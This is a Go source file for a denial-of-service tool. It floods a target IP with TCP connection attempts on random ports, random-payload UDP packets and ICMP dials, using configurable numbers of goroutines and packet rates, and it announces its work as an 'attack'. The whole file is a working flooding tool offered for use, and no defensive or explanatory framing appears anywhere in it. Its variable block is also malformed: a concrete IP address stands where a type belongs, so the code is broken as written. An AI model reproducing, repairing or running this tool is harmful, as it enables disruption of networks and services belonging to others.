package main

import (
	"flag"
	"fmt"
	"math/rand"
	"net"
	"os"
	"os/signal"
	"sync"
	"syscall"
	"time"
)

var (
	targetIP    172.67.128.210
	tcpThreads  int
	udpThreads  int
	icmpThreads int
	tcpRate     int
	udpRate     int
	icmpRate    int
	udpSize     int
	verbose     bool
)

func init() {
	flag.StringVar(&targetIP, "target", "", "Target IP address (e.g., 192.168.1.1)")
	flag.IntVar(&tcpThreads, "tcp-threads", 100, "Number of TCP goroutines")
	flag.IntVar(&udpThreads, "udp-threads", 50, "Number of UDP goroutines")
	flag.IntVar(&icmpThreads, "icmp-threads", 30, "Number of ICMP goroutines")
	flag.IntVar(&tcpRate, "tcp-rate", 1000, "TCP packets per second per thread (0 = unlimited)")
	flag.IntVar(&udpRate, "udp-rate", 500, "UDP packets per second per thread (0 = unlimited)")
	flag.IntVar(&icmpRate, "icmp-rate", 300, "ICMP packets per second per thread (0 = unlimited)")
	flag.IntVar(&udpSize, "udp-size", 1024, "UDP payload size (bytes)")
	flag.BoolVar(&verbose, "verbose", false, "Enable verbose logging")
	flag.Parse()

	if targetIP == "" {
		fmt.Println("Target IP is required. Usage:")
		flag.PrintDefaults()
		os.Exit(1)
	}
}

func tcpFlood(wg *sync.WaitGroup, stopChan <-chan struct{}) {
	defer wg.Done()

	for {
		select {
		case <-stopChan:
			return
		default:
			// Randomize the port for each TCP connection
			port := rand.Intn(65535-1) + 1
			target := fmt.Sprintf("%s:%d", targetIP, port)
			conn, err := net.DialTimeout("tcp", target, 2*time.Second)
			if err != nil {
				if verbose {
					fmt.Printf("TCP Error: %v\n", err)
				}
				continue
			}
			conn.Close()
			if tcpRate > 0 {
				time.Sleep(time.Second / time.Duration(tcpRate))
			}
		}
	}
}

func udpFlood(wg *sync.WaitGroup, stopChan <-chan struct{}) {
	defer wg.Done()

	// Randomize the port for each UDP packet
	port := rand.Intn(65535-1) + 1
	target := fmt.Sprintf("%s:%d", targetIP, port)
	conn, err := net.Dial("udp", target)
	if err != nil {
		fmt.Printf("UDP Dial Error: %v\n", err)
		return
	}
	defer conn.Close()

	rand.Seed(time.Now().UnixNano())
	payload := make([]byte, udpSize)

	for {
		select {
		case <-stopChan:
			return
		default:
			rand.Read(payload)
			_, err := conn.Write(payload)
			if err != nil && verbose {
				fmt.Printf("UDP Send Error: %v\n", err)
			}
			if udpRate > 0 {
				time.Sleep(time.Second / time.Duration(udpRate))
			}
		}
	}
}

func icmpFlood(wg *sync.WaitGroup, stopChan <-chan struct{}) {
	defer wg.Done()

	for {
		select {
		case <-stopChan:
			return
		default:
			// Simulate ICMP (ping) flood
			conn, err := net.Dial("ip4:icmp", targetIP)
			if err != nil {
				if verbose {
					fmt.Printf("ICMP Error: %v\n", err)
				}
				continue
			}
			conn.Close()
			if icmpRate > 0 {
				time.Sleep(time.Second / time.Duration(icmpRate))
			}
		}
	}
}

func main() {
	fmt.Printf("Starting MIXED TCP+UDP+ICMP Flood on %s\n", targetIP)
	fmt.Printf("TCP Threads: %d | UDP Threads: %d | ICMP Threads: %d\n", tcpThreads, udpThreads, icmpThreads)

	var wg sync.WaitGroup
	stopChan := make(chan struct{})

	// Handle Ctrl+C for graceful shutdown
	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)
	go func() {
		<-sigChan
		fmt.Println("\nStopping attack...")
		close(stopChan)
	}()

	// Launch TCP Attackers
	for i := 0; i < tcpThreads; i++ {
		wg.Add(1)
		go tcpFlood(&wg, stopChan)
	}

	// Launch UDP Attackers
	for i := 0; i < udpThreads; i++ {
		wg.Add(1)
		go udpFlood(&wg, stopChan)
	}

	// Launch ICMP Attackers
	for i := 0; i < icmpThreads; i++ {
		wg.Add(1)
		go icmpFlood(&wg, stopChan)
	}

	wg.Wait()
	fmt.Println("Attack stopped.")
}
